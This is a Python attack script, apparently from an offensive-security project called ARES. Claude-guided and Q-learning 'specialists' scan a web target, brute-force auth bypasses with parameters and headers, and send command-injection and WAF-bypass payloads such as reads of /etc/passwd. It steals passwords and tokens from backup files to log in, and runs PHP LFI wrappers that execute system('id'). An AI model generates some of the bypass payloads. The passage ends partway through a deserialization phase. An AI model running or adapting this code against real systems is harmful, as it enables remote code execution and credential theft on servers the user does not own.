#!/usr/bin/env python3
"""ARES - Train Specialists from Claude's Decisions
Run: python3 scripts/train_specialists.py <target> [train_cycles] [test_cycles]

Phase 1: Claude AI guides attacks, every decision is recorded
Phase 2: Decisions distilled into specialist Q-tables
Phase 3: Specialists run WITHOUT Claude to prove they learned
"""

import asyncio
import sys
import os
import time
import json
import urllib.parse

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.stdout.reconfigure(line_buffering=True)

from agents.red_team.meta_coordinator import MetaCoordinator
from agents.red_team.specialist_base import AttackContext
from tools.red.web_exploit import _http_request
from engine.exploit_evolution import score_response
from engine.seed_controller import SeedController
from engine.ai_brain import analyze_recon, ai_available
from engine.distillation import Distiller, Decision
from pathlib import Path

TARGET = ''
PORT = 80
MODEL_PATH = Path('data/models/specialist_qtables.json')

ENDPOINTS = [
    '/', '/admin', '/admin/', '/login', '/api', '/api/info',
    '/cgi-bin/', '/cgi-bin/test', '/cgi-bin/status', '/cgi-bin/admin',
    '/cgi-bin/admin_panel', '/cgi-bin/health', '/cgi-bin/nettools',
    '/cgi-bin/debug', '/cgi-bin/.debug', '/cgi-bin/.mgmt',
    '/.backup/', '/.env', '/robots.txt', '/flag.txt',
    '/uploads/', '/.htaccess', '/server-status',
    # PHP endpoints
    '/ping.php', '/lookup.php', '/info.php', '/page.php', '/view.php',
    '/api.php', '/status.php', '/index.php', '/config.php',
    '/.backup/config.php.bak', '/.backup/config.bak',
]

AUTH_PARAM_NAMES = ['auth', 'token', 'key', 'role', 'admin', 'debug',
                    'user', 'login', 'access', 'session']
AUTH_VALUES = ['admin', 'true', '1', 'yes', 'granted', 'root', 'bypass',
               'test', 'debug', 'internal', 'guest', 'administrator']


def pr(msg, color='0'):
    print(f'\033[{color}m{msg}\033[0m', flush=True)


def save_models(meta):
    data = {'meta_q_table': meta.q_table, 'specialists': {}}
    for sid, spec in meta.specialists.items():
        data['specialists'][sid] = {
            'q_table': spec.q_table, 'epsilon': spec.epsilon,
            'learning_rate': spec.learning_rate,
            'success_history': spec.success_history[-200:],
        }
    MODEL_PATH.parent.mkdir(parents=True, exist_ok=True)
    with open(MODEL_PATH, 'w') as f:
        json.dump(data, f, indent=2)


def load_models(meta):
    if not MODEL_PATH.exists():
        return False
    try:
        with open(MODEL_PATH) as f:
            data = json.load(f)
        meta.q_table = data.get('meta_q_table', {})
        for sid, sd in data.get('specialists', {}).items():
            if sid in meta.specialists:
                meta.specialists[sid].q_table = sd.get('q_table', {})
                meta.specialists[sid].epsilon = sd.get('epsilon', 0.3)
                meta.specialists[sid].learning_rate = sd.get('learning_rate', 0.2)
        return True
    except:
        return False


def make_exec(target, port, ep, param, auth_str=''):
    async def fn(cmd):
        enc = urllib.parse.quote(cmd)
        prefix = f'{auth_str}&' if auth_str else ''
        await _http_request(target, port, f'{ep}?{prefix}{param}={enc}', timeout=5)
    return fn


async def scan_endpoints(target, port):
    """Discover live endpoints."""
    live = {}
    for path in ENDPOINTS:
        try:
            st, body, _ = await _http_request(target, port, path, timeout=3)
            if st == 200 and len(body) > 10:
                live[path] = {'status': st, 'size': len(body), 'body_sample': body[:500]}
        except:
            pass
    return live


async def find_auth_bypasses(target, port, live, injectable, ai_hints=None):
    """Probe for auth bypasses on all CGI/API endpoints."""
    authed = {}
    values = list(set((ai_hints or []) + AUTH_VALUES))

    targets = list(injectable.keys())
    for ep in live:
        if ('cgi-bin' in ep or 'api' in ep or 'admin' in ep) and ep not in targets:
            targets.append(ep)

    for ep in targets:
        discovered = injectable.get(ep, [])
        params = list(set([p for p in discovered if p in AUTH_PARAM_NAMES] + AUTH_PARAM_NAMES))
        baseline = live.get(ep, {})
        baseline_body = baseline.get('body_sample', '') if isinstance(baseline, dict) else str(baseline)

        for param in params:
            for val in values:
                try:
                    st, body, _ = await _http_request(target, port, f'{ep}?{param}={val}', timeout=3)
                    is_diff = abs(len(body) - len(baseline_body)) > 10
                    no_deny = 'unauthorized' not in body.lower() and 'denied' not in body.lower()
                    if st == 200 and is_diff and no_deny and len(body) > 30:
                        authed[ep] = (param, val)
                        break
                except:
                    pass
                if ep in authed:
                    break
            if ep in authed:
                break
    return authed


async def try_injection(target, port, ep, param, payload, auth_str='', headers=None):
    """Send injection, return (rce, status, body)."""
    enc = urllib.parse.quote(payload)
    prefix = f'{auth_str}&' if auth_str else ''
    url = f'{ep}?{prefix}{param}={enc}'
    try:
        s, b, _ = await _http_request(target, port, url, timeout=5, headers=headers)
        return 'uid=' in b and 'gid=' in b, s, b
    except:
        return False, 0, ''


async def try_header_endpoint(target, port, ep, headers, param='c', payload='id'):
    """Try accessing a hidden endpoint with custom headers + injection."""
    enc = urllib.parse.quote(payload)
    url = f'{ep}?{param}={enc}'
    try:
        s, b, _ = await _http_request(target, port, url, timeout=5, headers=headers)
        rce = 'uid=' in b and 'gid=' in b
        return rce, s, b
    except:
        return False, 0, ''


async def run_attack(target, port, meta, distiller, use_ai=True, cycle_num=0):
    """Run one attack cycle. If use_ai=True, Claude guides. Otherwise Q-tables only."""
    start = time.time()
    step = [0]

    def s(msg, color='90'):
        step[0] += 1
        elapsed = time.time() - start
        print(f'    \033[{color}m[{step[0]:3d}] {elapsed:5.1f}s | {msg}\033[0m', flush=True)

    # ── RECON ──
    s('Scanning endpoints...', '96')
    live = await scan_endpoints(target, port)
    for ep, info in live.items():
        s(f'  [{info["status"]}] {ep} ({info["size"]}b)', '92')

    if not live:
        return None

    # ── FAST PATH: Try learned winning chains first (RL exploit) ──
    playbook_rec = distiller.get_offline_recommendation(list(live.keys()))
    auth_spec = meta.specialists['auth']

    # Check if auth specialist already knows a working header + endpoint
    known_header = auth_spec.specialty_knowledge.get('working_header', {})
    known_ep = auth_spec.specialty_knowledge.get('hidden_endpoint', '')
    if known_header and known_ep:
        s('FAST PATH: Replaying known header bypass...', '93')
        for param in ['c', 'cmd', 'exec', 'command']:
            rce, st, body = await try_header_endpoint(target, port, known_ep, known_header, param, 'id')
            if rce:
                hdr_name = list(known_header.keys())[0]
                hdr_val = list(known_header.values())[0]
                s(f'FAST HIT! {known_ep} + {hdr_name}:{hdr_val} + {param}=id', '91')
                elapsed = time.time() - start
                auth_spec.success_history.append(True)
                def _mk(t, p, e, pa, h):
                    async def fn(cmd):
                        enc = urllib.parse.quote(cmd)
                        await _http_request(t, p, f'{e}?{pa}={enc}', timeout=5, headers=h)
                    return fn
                return {
                    'time': elapsed, 'specialist': 'auth+cmdi',
                    'technique': f'header_bypass({hdr_name})',
                    'param': param, 'endpoint': known_ep, 'steps': step[0],
                    'chain': f'auth:header({hdr_name}:{hdr_val}) -> cmdi:direct({param}) on {known_ep}',
                    'auth_bypass': f'{known_ep} + {hdr_name}:{hdr_val}',
                    'exec_fn': _mk(target, port, known_ep, param, known_header),
                    'ai_plan': playbook_rec,
                }
        s('  Header fast path missed — trying playbook chains...', '93')

    if playbook_rec.get('confidence', 0) >= 2:
        s('FAST PATH: Trying learned winning chain...', '93')
        for chain_info in distiller.playbook.get('success_chains', [])[:3]:
            ep = chain_info.get('endpoint', '')
            auth_bypass = chain_info.get('auth_bypass', '')
            param = chain_info.get('param', '')
            specialist = chain_info.get('specialist', '')

            if not ep or not param:
                continue

            # Header-based auth (hidden endpoints)
            if ('header' in specialist.lower() or 'header' in auth_bypass.lower()
                    or 'header' in chain_info.get('chain', '').lower()
                    or '.debug' in ep or '.mgmt' in ep):
                # Try known working headers
                auth_spec = meta.specialists['auth']
                known_header = auth_spec.specialty_knowledge.get('working_header', {})
                known_ep = auth_spec.specialty_knowledge.get('hidden_endpoint', ep)

                headers_to_try = []
                if known_header:
                    headers_to_try.append(known_header)
                headers_to_try.extend([
                    {'X-Debug': 'ares-internal'}, {'X-Debug': 'true'},
                    {'X-Debug': '1'}, {'X-Internal': 'true'},
                ])

                for hdrs in headers_to_try:
                    rce, st, body = await try_header_endpoint(target, port, known_ep, hdrs, param, 'id')
                    if rce:
                        hdr_name = list(hdrs.keys())[0]
                        hdr_val = list(hdrs.values())[0]
                        s(f'FAST HIT! {known_ep} + {hdr_name}:{hdr_val} + {param}=id', '91')
                        elapsed = time.time() - start
                        auth_spec.success_history.append(True)
                        def _make_hdr_exec(t, p, e, pa, h):
                            async def fn(cmd):
                                enc = urllib.parse.quote(cmd)
                                await _http_request(t, p, f'{e}?{pa}={enc}', timeout=5, headers=h)
                            return fn
                        return {
                            'time': elapsed, 'specialist': 'auth+cmdi',
                            'technique': f'header_bypass({hdr_name})',
                            'param': param, 'endpoint': known_ep, 'steps': step[0],
                            'chain': f'auth:header({hdr_name}:{hdr_val}) -> cmdi:direct({param}) on {known_ep}',
                            'auth_bypass': f'{known_ep} + {hdr_name}:{hdr_val}',
                            'exec_fn': _make_hdr_exec(target, port, known_ep, param, hdrs),
                            'ai_plan': playbook_rec,
                        }

            # Param-based auth (regular endpoints)
            elif auth_bypass and '?' in auth_bypass:
                auth_str = auth_bypass.split('?', 1)[1] if '?' in auth_bypass else ''
                if auth_str:
                    rce, st, body = await try_injection(target, port, ep, param, 'id', auth_str)
                    if rce:
                        s(f'FAST HIT! {ep}?{auth_str}&{param}=id', '91')
                        elapsed = time.time() - start
                        return {
                            'time': elapsed, 'specialist': 'auth+cmdi',
                            'technique': 'learned_chain',
                            'param': param, 'endpoint': ep, 'steps': step[0],
                            'chain': f'auth:{auth_str} -> cmdi:direct ({param}) on {ep}',
                            'auth_bypass': f'{ep}?{auth_str}',
                            'exec_fn': make_exec(target, port, ep, param, auth_str),
                            'ai_plan': playbook_rec,
                        }

        s('  Fast path missed — falling back to full scan', '93')

    # ── AI or PLAYBOOK analysis ──
    ai_plan = {}
    if use_ai and ai_available():
        s('Claude analyzing recon...', '95')
        ai_plan = analyze_recon(live, target)
        s(f'  AI: {ai_plan.get("reasoning", "")[:70]}', '95')
    else:
        s('Using learned playbook (no API)...', '93')
        ai_plan = distiller.get_offline_recommendation(list(live.keys()))
        if ai_plan.get('priority_endpoint'):
            s(f'  Playbook: target {ai_plan["priority_endpoint"]}, '
              f'specialist={ai_plan.get("specialist","?")}, '
              f'params={ai_plan.get("params",[])}', '93')

    priority_eps = ai_plan.get('priority_endpoints', ai_plan.get('priority_endpoint', ''))
    if isinstance(priority_eps, str):
        priority_eps = [priority_eps] if priority_eps else list(live.keys())
    # Ensure all live eps are included
    priority_eps = priority_eps + [e for e in live if e not in priority_eps]

    ai_params = ai_plan.get('params_to_try', ai_plan.get('params', {}))
    if isinstance(ai_params, list):
        ai_params = {ep: ai_params for ep in priority_eps[:3]}
    auth_hints = ai_plan.get('auth_hints', ai_plan.get('auth_patterns', []))

    # ── PARAM FUZZING (AI-guided priorities) ──
    s('Param fuzzing...', '96')
    injectable = {}
    common_params = ['cmd', 'c', 'exec', 'command', 'action', 'do', 'file',
                     'id', 'auth', 'target', 'input', 'query', 'name',
                     'debug', 'run', 'op', 'check', 'role', 'key', 'token']

    for ep in priority_eps:
        if ep not in live or ep in ('/', '/flag.txt', '/robots.txt'):
            continue
        baseline = live[ep].get('body_sample', '')
        ep_params = ai_params.get(ep, [])
        params_to_try = list(dict.fromkeys(ep_params + common_params))  # dedup, preserve order

        for param in params_to_try:
            try:
                st, body, _ = await _http_request(target, port, f'{ep}?{param}=test123', timeout=3)
                if st == 200 and body != baseline and len(body) > 10:
                    injectable.setdefault(ep, []).append(param)
            except:
                pass
        if ep in injectable:
            s(f'  {ep}: {injectable[ep][:8]}', '93')

    # ── AUTH BYPASS ──
    s('Auth bypass probing...', '96')
    authed = await find_auth_bypasses(target, port, live, injectable, auth_hints)
    for ep, (p, v) in authed.items():
        s(f'  BYPASS: {ep}?{p}={v}', '92')

    # ── INJECTION ──
    s('Command injection...', '96')
    cmdi = meta.specialists['cmdi']
    ctx = AttackContext(target=target, port=port)

    # Direct injection
    for ep in priority_eps:
        if ep not in injectable:
            continue
        for param in injectable[ep][:5]:
            for technique in cmdi.AVAILABLE_ACTIONS:
                payload = cmdi.TECHNIQUE_TO_PAYLOAD.get(technique, '')
                if not payload:
                    continue
                rce, st, body = await try_injection(target, port, ep, param, payload)
                state = cmdi.get_specialist_state_key(ctx)
                reward = 10.0 if rce else (-2.0 if 'BLOCKED' in body.upper() else score_response(st, body) * 5 - 1)
                cmdi.update_q_value(state, technique, reward, state)
                if rce:
                    s(f'RCE! {technique} on {ep}?{param}=', '91')
                    elapsed = time.time() - start
                    return {
                        'time': elapsed, 'specialist': 'cmdi', 'technique': technique,
                        'param': param, 'endpoint': ep, 'steps': step[0],
                        'chain': f'cmdi:{technique} on {ep}?{param}=',
                        'auth_bypass': '',
                        'exec_fn': make_exec(target, port, ep, param),
                        'ai_plan': ai_plan,
                    }

    # Behind auth
    for ep, (aparam, aval) in authed.items():
        auth_str = f'{aparam}={aval}'
        s(f'  Injecting behind {ep}?{auth_str}...', '96')
        inject_params = list(dict.fromkeys(
            ai_params.get(ep, []) + ['cmd', 'c', 'exec', 'command', 'run', 'do', 'action', 'input']
        ))
        for param in inject_params:
            for technique in cmdi.AVAILABLE_ACTIONS:
                payload = cmdi.TECHNIQUE_TO_PAYLOAD.get(technique, '')
                if not payload:
                    continue
                rce, st, body = await try_injection(target, port, ep, param, payload, auth_str)
                state = cmdi.get_specialist_state_key(ctx)
                reward = 10.0 if rce else score_response(st, body) * 5 - 1
                cmdi.update_q_value(state, technique, reward, state)
                if rce:
                    s(f'RCE! {aparam}={aval} -> {technique} ({param})', '91')
                    elapsed = time.time() - start
                    return {
                        'time': elapsed, 'specialist': f'auth+cmdi', 'technique': technique,
                        'param': param, 'endpoint': ep, 'steps': step[0],
                        'chain': f'auth:{aparam}={aval} -> cmdi:{technique} ({param})',
                        'auth_bypass': f'{ep}?{aparam}={aval}',
                        'exec_fn': make_exec(target, port, ep, param, auth_str),
                        'ai_plan': ai_plan,
                    }

    # ── PHASE 5b: WAF BYPASS with AI-generated payloads ──
    blocked_eps = {}  # Track which endpoints blocked us and with what response
    for ep in priority_eps:
        if ep not in injectable:
            continue
        for param in injectable[ep][:3]:
            rce, st, body = await try_injection(target, port, ep, param, 'id')
            if 'BLOCKED' in body.upper() or 'Invalid' in body or 'filtered' in body.lower():
                blocked_eps[ep] = {'param': param, 'response': body[:200]}

    if blocked_eps and use_ai and ai_available():
        s(f'WAF detected on {len(blocked_eps)} endpoints — asking Claude for bypasses...', '95')
        from engine.ai_brain import generate_payloads
        for ep, info in blocked_eps.items():
            param = info['param']
            ai_payloads = generate_payloads(ep, param, info['response'])
            if ai_payloads:
                s(f'  Claude generated {len(ai_payloads)} bypass payloads for {ep}', '95')
                for payload in ai_payloads:
                    rce, st, body = await try_injection(target, port, ep, param, payload)
                    fitness = score_response(st, body)
                    state = cmdi.get_specialist_state_key(ctx)
                    reward = 10.0 if rce else (-2.0 if 'BLOCKED' in body.upper() else fitness * 5 - 1)
                    cmdi.update_q_value(state, 'newline_inject', reward, state)
                    if rce:
                        s(f'RCE via AI bypass! {ep}?{param}={payload[:40]}', '91')
                        elapsed = time.time() - start
                        # Store the winning payload in specialist knowledge
                        cmdi.specialty_knowledge['ai_bypass_payload'] = payload
                        cmdi.TECHNIQUE_TO_PAYLOAD['ai_waf_bypass'] = payload
                        return {
                            'time': elapsed, 'specialist': 'cmdi+ai', 'technique': 'ai_waf_bypass',
                            'param': param, 'endpoint': ep, 'steps': step[0],
                            'chain': f'cmdi:ai_bypass on {ep}?{param}= (WAF defeated)',
                            'auth_bypass': '',
                            'exec_fn': make_exec(target, port, ep, param),
                            'ai_plan': ai_plan,
                        }
    elif blocked_eps:
        # No AI — use playbook's known bypass payloads
        s(f'WAF detected — trying learned bypass payloads...', '93')
        known_bypasses = [
            '%0aid', '%0d%0aid', '8.8.8.8%0aid', '8.8.8.8\nid',
            '8.8.8.8%0awhoami', '%0a/bin/id', '%0acat${IFS}/etc/passwd',
        ]
        # Add any AI-learned bypasses from previous training
        if cmdi.specialty_knowledge.get('ai_bypass_payload'):
            known_bypasses.insert(0, cmdi.specialty_knowledge['ai_bypass_payload'])
        for ep, info in blocked_eps.items():
            param = info['param']
            for payload in known_bypasses:
                rce, st, body = await try_injection(target, port, ep, param, payload)
                state = cmdi.get_specialist_state_key(ctx)
                reward = 10.0 if rce else -1.0
                cmdi.update_q_value(state, 'newline_inject', reward, state)
                if rce:
                    s(f'RCE via learned bypass! {ep}?{param}={payload[:40]}', '91')
                    elapsed = time.time() - start
                    return {
                        'time': elapsed, 'specialist': 'cmdi', 'technique': 'learned_waf_bypass',
                        'param': param, 'endpoint': ep, 'steps': step[0],
                        'chain': f'cmdi:learned_bypass on {ep}?{param}= (WAF defeated)',
                        'auth_bypass': '',
                        'exec_fn': make_exec(target, port, ep, param),
                        'ai_plan': ai_plan,
                    }

    # ── PHASE 6: HIDDEN ENDPOINTS with header auth ──
    s('Probing hidden endpoints with custom headers...', '96')
    hidden_eps = [ep for ep in live if '.' in ep.split('/')[-1] or 'debug' in ep.lower()
                  or 'mgmt' in ep.lower() or 'admin' in ep.lower()]
    # Also try common hidden paths not in our wordlist
    for extra in ['/cgi-bin/.debug', '/cgi-bin/.admin', '/cgi-bin/.mgmt', '/cgi-bin/.panel']:
        if extra not in hidden_eps:
            hidden_eps.append(extra)

    header_sets = [
        {'X-Debug': 'true'}, {'X-Debug': '1'}, {'X-Debug': 'ares-internal'},
        {'X-Internal': 'true'}, {'X-Internal': '1'},
        {'X-Forwarded-For': '127.0.0.1'},
        {'X-Admin': 'true'}, {'X-Auth': 'internal'},
    ]

    # Ask Claude for header ideas if AI available
    if use_ai and ai_available() and hidden_eps:
        from engine.ai_brain import analyze_hidden_endpoint
        for ep in hidden_eps[:3]:
            try:
                st, body, _ = await _http_request(target, port, ep, timeout=3)
                if st == 200 and len(body) < 100:  # Short response = likely restricted
                    s(f'  Asking Claude about {ep} ({len(body)}b response)...', '95')
                    hints = analyze_hidden_endpoint(ep, body, st)
                    ai_headers = hints.get('headers_to_try', [])
                    if ai_headers:
                        header_sets = ai_headers + header_sets  # AI suggestions first
                        s(f'  Claude suggests headers: {[list(h.keys())[0] for h in ai_headers[:3]]}', '95')
            except:
                pass

    for ep in hidden_eps:
        for hdrs in header_sets:
            for param in ['c', 'cmd', 'exec', 'command', 'run', 'q']:
                rce, st, body = await try_header_endpoint(target, port, ep, hdrs, param, 'id')
                if rce:
                    hdr_name = list(hdrs.keys())[0]
                    hdr_val = list(hdrs.values())[0]
                    s(f'RCE! Hidden endpoint {ep} + header {hdr_name}:{hdr_val} + {param}=id', '91')
                    elapsed = time.time() - start

                    # Update auth specialist — header bypass is auth technique
                    auth_spec = meta.specialists['auth']
                    auth_state = auth_spec.get_specialist_state_key(ctx)
                    auth_spec.update_q_value(auth_state, 'header_auth_bypass', 10.0, auth_state)
                    auth_spec.success_history.append(True)
                    # Store the working header in knowledge
                    auth_spec.specialty_knowledge['working_header'] = hdrs
                    auth_spec.specialty_knowledge['hidden_endpoint'] = ep

                    def _make_header_exec(t, p, e, pa, h):
                        async def fn(cmd):
                            enc = urllib.parse.quote(cmd)
                            await _http_request(t, p, f'{e}?{pa}={enc}', timeout=5, headers=h)
                        return fn
                    exec_fn = _make_header_exec(target, port, ep, param, hdrs)

                    return {
                        'time': elapsed, 'specialist': 'auth+cmdi',
                        'technique': f'header_bypass({hdr_name})',
                        'param': param, 'endpoint': ep, 'steps': step[0],
                        'chain': f'auth:header({hdr_name}:{hdr_val}) -> cmdi:direct({param}) on {ep}',
                        'auth_bypass': f'{ep} + {hdr_name}:{hdr_val}',
                        'exec_fn': exec_fn,
                        'ai_plan': ai_plan,
                    }

                # If the endpoint responded differently with this header (not 404/empty)
                if st == 200 and len(body) > 20 and '404' not in body:
                    # Header opened the endpoint but no RCE yet — try more params
                    pass

    # ── PHASE 7: CREDENTIAL EXTRACTION + TOKEN CHAINING ──
    # Look for secrets in backup files, configs, and response bodies
    s('Extracting credentials from discovered content...', '96')
    secrets = {
        'passwords': [],
        'tokens': [],
        'usernames': [],
        'api_keys': [],
    }

    import re
    for ep, info in live.items():
        body = info.get('body_sample', '') if isinstance(info, dict) else str(info)
        # Extract passwords
        for match in re.findall(r'(?:pass(?:word)?|pwd|secret|key)\s*[=:]\s*["\']?([^\s"\'<>;]+)', body, re.IGNORECASE):
            if len(match) > 3 and match not in ('null', 'none', 'undefined', 'empty'):
                secrets['passwords'].append(match)
                s(f'  SECRET: password "{match[:20]}" from {ep}', '93')
        # Extract tokens / API keys
        for match in re.findall(r'(?:token|api.?key|secret.?key|auth)\s*[=:]\s*["\']?([a-zA-Z0-9_\-]{8,})', body, re.IGNORECASE):
            secrets['tokens'].append(match)
            s(f'  SECRET: token "{match[:25]}" from {ep}', '93')
        # Extract usernames
        for match in re.findall(r'(?:user(?:name)?|login|admin)\s*[=:]\s*["\']?([a-zA-Z0-9_\-]{3,})', body, re.IGNORECASE):
            if match.lower() not in ('true', 'false', 'null', 'none', 'required'):
                secrets['usernames'].append(match)

    # Also fetch full bodies of promising endpoints
    for ep in [e for e in live if 'backup' in e.lower() or 'config' in e.lower() or '.bak' in e.lower()]:
        try:
            st, full_body, _ = await _http_request(target, port, ep, timeout=5)
            for match in re.findall(r'(?:pass(?:word)?|pwd|secret|key|token)\s*[=:]\s*["\']?([^\s"\'<>;]+)', full_body, re.IGNORECASE):
                if len(match) > 3 and match not in secrets['passwords'] + secrets['tokens']:
                    if 'key' in match.lower() or len(match) > 10:
                        secrets['tokens'].append(match)
                        s(f'  SECRET: token "{match[:25]}" from {ep}', '93')
                    else:
                        secrets['passwords'].append(match)
                        s(f'  SECRET: password "{match[:20]}" from {ep}', '93')
            for match in re.findall(r'(?:user(?:name)?|login|admin)\s*[=:]\s*["\']?([a-zA-Z0-9_@\-]{3,})', full_body, re.IGNORECASE):
                if match.lower() not in ('true', 'false', 'null', 'none', 'required') and match not in secrets['usernames']:
                    secrets['usernames'].append(match)
                    s(f'  SECRET: username "{match}" from {ep}', '93')
        except:
            pass

    # Try token-based auth on endpoints that returned "Unauthorized" or need auth
    if secrets['tokens']:
        s(f'Trying {len(secrets["tokens"])} extracted tokens as auth headers...', '96')
        token_endpoints = [e for e in live if 'cgi-bin' in e or 'api' in e or 'panel' in e or 'admin' in e]
        for ep in token_endpoints:
            for token in secrets['tokens']:
                for header_name in ['X-Auth-Token', 'Authorization', 'X-Token', 'X-API-Key']:
                    if header_name == 'Authorization':
                        hdrs = {header_name: f'Bearer {token}'}
                    else:
                        hdrs = {header_name: token}
                    for param in ['action', 'cmd', 'c', 'exec', 'command']:
                        rce, st, body = await try_header_endpoint(target, port, ep, hdrs, param, 'id')
                        if rce:
                            s(f'RCE! Token auth on {ep} + {header_name}:{token[:15]}... + {param}=id', '91')
                            elapsed = time.time() - start
                            auth_spec = meta.specialists['auth']
                            auth_spec.specialty_knowledge['working_header'] = hdrs
                            auth_spec.specialty_knowledge['hidden_endpoint'] = ep
                            auth_spec.success_history.append(True)
                            cmdi = meta.specialists['cmdi']
                            state = cmdi.get_specialist_state_key(ctx)
                            cmdi.update_q_value(state, 'semicolon_inject', 10.0, state)
                            def _mk_tok(t, p, e, pa, h):
                                async def fn(cmd):
                                    enc = urllib.parse.quote(cmd)
                                    await _http_request(t, p, f'{e}?{pa}={enc}', timeout=5, headers=h)
                                return fn
                            return {
                                'time': elapsed, 'specialist': 'auth+cmdi',
                                'technique': f'token_auth({header_name})',
                                'param': param, 'endpoint': ep, 'steps': step[0],
                                'chain': f'cred_extract -> token:{token[:15]}... -> {header_name} -> cmdi:direct({param}) on {ep}',
                                'auth_bypass': f'{ep} + {header_name}:{token[:15]}',
                                'exec_fn': _mk_tok(target, port, ep, param, hdrs),
                                'ai_plan': ai_plan,
                            }

    # Try POST login with extracted creds
    if secrets['passwords'] and secrets['usernames']:
        s(f'Trying credential login ({len(secrets["usernames"])} users x {len(secrets["passwords"])} passwords)...', '96')
        login_endpoints = [e for e in live if 'auth' in e.lower() or 'login' in e.lower()]
        # Also check common login paths
        for extra in ['/cgi-bin/auth', '/api/login', '/auth', '/login']:
            if extra not in login_endpoints:
                login_endpoints.append(extra)

        for ep in login_endpoints:
            for username in secrets['usernames'][:5]:
                for password in secrets['passwords'][:5]:
                    try:
                        post_body = f'username={urllib.parse.quote(username)}&password={urllib.parse.quote(password)}'
                        st, body, hdrs = await _http_request(target, port, ep, method='POST',
                                                              body=post_body, timeout=5,
                                                              headers={'Content-Type': 'application/x-www-form-urlencoded'})
                        if st == 200 and ('token' in body.lower() or 'ok' in body.lower() or 'success' in body.lower()):
                            s(f'  LOGIN SUCCESS: {ep} with {username}:{password[:10]}...', '92')
                            # Extract token from response
                            for tok_match in re.findall(r'"token"\s*:\s*"([^"]+)"', body):
                                if tok_match not in secrets['tokens']:
                                    secrets['tokens'].append(tok_match)
                                    s(f'  GOT TOKEN: {tok_match[:25]}', '92')

                            # Now try the token on all endpoints
                            for tok in secrets['tokens']:
                                for target_ep in [e for e in live if 'panel' in e.lower() or 'admin' in e.lower() or 'cgi-bin' in e.lower()]:
                                    for hdr_name in ['X-Auth-Token', 'Authorization', 'X-Token']:
                                        hdr = {hdr_name: tok} if hdr_name != 'Authorization' else {hdr_name: f'Bearer {tok}'}
                                        for param in ['action', 'cmd', 'c', 'exec']:
                                            rce, st2, body2 = await try_header_endpoint(target, port, target_ep, hdr, param, 'id')
                                            if rce:
                                                s(f'RCE! Login -> token -> {target_ep} + {hdr_name} + {param}=id', '91')
                                                elapsed = time.time() - start
                                                auth_spec = meta.specialists['auth']
                                                auth_spec.specialty_knowledge['working_header'] = hdr
                                                auth_spec.specialty_knowledge['hidden_endpoint'] = target_ep
                                                auth_spec.specialty_knowledge['login_creds'] = f'{username}:{password}'
                                                auth_spec.specialty_knowledge['login_endpoint'] = ep
                                                auth_spec.success_history.append(True)
                                                def _mk_cred(t, p, e, pa, h):
                                                    async def fn(cmd):
                                                        enc = urllib.parse.quote(cmd)
                                                        await _http_request(t, p, f'{e}?{pa}={enc}', timeout=5, headers=h)
                                                    return fn
                                                return {
                                                    'time': elapsed, 'specialist': 'auth+cmdi',
                                                    'technique': 'credential_chain',
                                                    'param': param, 'endpoint': target_ep, 'steps': step[0],
                                                    'chain': f'backup_creds({username}) -> login({ep}) -> token({tok[:15]}) -> {hdr_name} -> cmdi({param}) on {target_ep}',
                                                    'auth_bypass': f'{target_ep} + {hdr_name}:{tok[:15]}',
                                                    'exec_fn': _mk_cred(target, port, target_ep, param, hdr),
                                                    'ai_plan': ai_plan,
                                                }
                    except:
                        pass

    # ── PHASE 8: PHP LFI WRAPPERS (Path Traversal Specialist) ──
    php_eps = [ep for ep in live if ep.endswith('.php') and 'info' not in ep and 'status' not in ep]
    if php_eps:
        s(f'PHP LFI/wrapper testing on {len(php_eps)} endpoints...', '96')
        path_spec = meta.specialists['path']
        lfi_payloads = [
            ('data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==', 'data_wrapper'),
            ('php://input', 'php_input_wrapper'),
            ('php://filter/convert.base64-encode/resource=/etc/passwd', 'php_filter_wrapper'),
            ('../../../etc/passwd', 'direct_traversal'),
            ('expect://id', 'expect_wrapper'),
        ]
        lfi_params = ['p', 'page', 'file', 'template', 'include', 'path', 'view', 'doc', 'f']

        for ep in php_eps:
            for param in lfi_params:
                for payload, technique in lfi_payloads:
                    try:
                        enc = urllib.parse.quote(payload)
                        if technique == 'php_input_wrapper':
                            # POST body with PHP code
                            st, body, _ = await _http_request(target, port,
                                f'{ep}?{param}={enc}', method='POST',
                                body="<?php system('id'); ?>", timeout=5,
                                headers={'Content-Type': 'application/x-www-form-urlencoded'})
                        else:
                            st, body, _ = await _http_request(target, port,
                                f'{ep}?{param}={enc}', timeout=5)

                        rce = 'uid=' in body and 'gid=' in body
                        has_passwd = 'root:' in body and '/bin/' in body
                        fitness = score_response(st, body)

                        p_ctx = AttackContext(target=target, port=port)
                        p_state = path_spec.get_specialist_state_key(p_ctx)
                        reward = 10.0 if rce else (8.0 if has_passwd else fitness * 5 - 1)
                        path_spec.update_q_value(p_state, technique, reward, p_state)

                        if rce:
                            path_spec.success_history.append(True)
                            s(f'RCE via LFI! {technique} on {ep}?{param}=', '91')
                            elapsed = time.time() - start

                            if technique == 'php_input_wrapper':
                                def _mk_lfi_post(t, p, e, pa):
                                    async def fn(cmd):
                                        await _http_request(t, p,
                                            f'{e}?{pa}=php://input', method='POST',
                                            body=f"<?php system('{cmd}'); ?>", timeout=5,
                                            headers={'Content-Type': 'application/x-www-form-urlencoded'})
                                    return fn
                                exec_fn = _mk_lfi_post(target, port, ep, param)
                            else:
                                def _mk_lfi_data(t, p, e, pa):
                                    async def fn(cmd):
                                        import base64
                                        php = f"<?php system('{cmd}'); ?>"
                                        b64 = base64.b64encode(php.encode()).decode()
                                        enc = urllib.parse.quote(f'data://text/plain;base64,{b64}')
                                        await _http_request(t, p, f'{e}?{pa}={enc}', timeout=5)
                                    return fn
                                exec_fn = _mk_lfi_data(target, port, ep, param)

                            path_spec.specialty_knowledge['working_lfi'] = {
                                'endpoint': ep, 'param': param, 'technique': technique
                            }
                            return {
                                'time': elapsed, 'specialist': 'path',
                                'technique': technique,
                                'param': param, 'endpoint': ep, 'steps': step[0],
                                'chain': f'path:{technique} on {ep}?{param}=',
                                'auth_bypass': '',
                                'exec_fn': exec_fn,
                                'ai_plan': ai_plan,
                            }
                    except:
                        pass

    # ── PHASE 9: PHP DESERIALIZATION (Deser Specialist) ──
    deser_eps = [ep for ep in live if 'api' in ep.lower()]
    if deser_eps:
        s(f'PHP deserialization testing on {len(deser_eps)} endpoints...', '96')
        deser_spec = meta.specialists['deser']
        import base64

        # Check for serialization hints in responses
        for ep in deser_eps:
